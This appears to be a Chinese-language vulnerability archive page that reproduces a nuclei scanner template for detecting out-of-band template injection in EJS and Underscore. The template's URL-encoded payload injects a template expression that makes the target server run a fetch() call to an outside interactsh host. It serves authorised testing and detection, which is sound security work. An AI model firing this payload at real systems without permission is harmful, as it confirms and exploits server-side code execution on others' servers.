---
title: 'ejs-underscore-oob: Ejs AND Underscore - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ejs-underscore-oob
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/ejs-underscore-oob.yaml
biupoc_url: https://poc.biu.life/ti/qyEJpUXoNQvUGBGbcglkCjKYQ5OvsIEl2l95ieuTeabqR0pSZbyED9vQrF67vD3l13P12u_PIHee03r7poU3HisSJeX8RuK9-58j2k7xOyUxpk47vvFnIg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/ejs-underscore-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://s4e.io/tools/ejs-and-underscore-out-of-band-template-injection-ssti-scanner
- https://nuclei-templates.com/vulnerability/dast/
---

# ejs-underscore-oob: Ejs AND Underscore - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qyEJpUXoNQvUGBGbcglkCjKYQ5OvsIEl2l95ieuTeabqR0pSZbyED9vQrF67vD3l13P12u_PIHee03r7poU3HisSJeX8RuK9-58j2k7xOyUxpk47vvFnIg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ejs-underscore-oob
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ejs-underscore-oob

info:
  name: Ejs AND Underscore - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://ejs.co/
    - https://underscorejs.org/
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

variables:
  prefix: "{{rand_text_alpha(5)}}"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - '%3C%25%3Dfunction%28%29%7Bfetch%28%22http%3A%2F%2F{{interactsh-url}}%22%2C%20%7B%0A%20%20headers%3A%20%7B%0A%20%20%20%20%22{{prefix}}%22%3A%20%22application%2Fjson%22%0A%20%20%7D%0A%7D%29%7D%28%29%25%3E'

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'http')"
          - "contains(to_lower(interactsh_request), to_lower(prefix))"
        condition: and
# digest: 4a0a00473045022100a775f3363de455c0b45e75fa98cb5999f4351b2120128297e47b448e1238af2202202a6eebf4e6407cbea04c85ccafe8da054a3a6bc10b54de2644442111b3653ed4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ejs-underscore-oob-ejs-and-underscore-out-of-band-template-injection.yaml`](../../pocs/2025/2025_ejs-underscore-oob-ejs-and-underscore-out-of-band-template-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/ejs-underscore-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://s4e.io/tools/ejs-and-underscore-out-of-band-template-injection-ssti-scanner
- https://nuclei-templates.com/vulnerability/dast/
